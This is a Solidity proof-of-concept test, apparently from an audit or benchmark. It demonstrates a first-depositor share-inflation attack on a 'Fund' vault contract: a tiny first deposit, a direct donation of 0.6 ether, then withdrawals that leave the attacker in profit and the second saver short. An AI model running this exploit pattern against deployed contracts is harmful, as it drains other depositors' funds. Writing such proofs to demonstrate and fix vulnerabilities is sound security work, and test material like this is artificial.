// SPDX-License-Identifier: Apache-2.0
// Proves: first-deposit
pragma solidity 0.8.35;
import {Fund} from "../src/Target.sol";

contract Saver {
    receive() external payable {}
    function put(Fund c) external payable returns (uint256) { return c.buy{value: msg.value}(); }
    function get(Fund c, uint256 units) external { c.sell(units); }
}

contract Proof {
    function test_first_saver_takes_money_from_the_second() external {
        Fund c = new Fund();
        Saver first = new Saver();
        Saver second = new Saver();
        // The smallest first deposit the contract accepts: 1, or just above a locked amount of 1000.
        uint256 small = 1;
        uint256 units;
        try first.put{value: 1}(c) returns (uint256 u) { units = u; } catch {}
        if (units == 0) units = first.put{value: small = 1001}(c);
        uint256 spent = small + 0.6 ether;
        (bool ok, ) = address(c).call{value: 0.6 ether}("");
        require(ok);
        uint256 got = second.put{value: 1 ether}(c);
        first.get(c, units);
        second.get(c, got);
        require(address(first).balance > spent, "the attacker made no profit");
        require(address(second).balance < 0.9 ether, "the second saver lost little or nothing");
    }
}
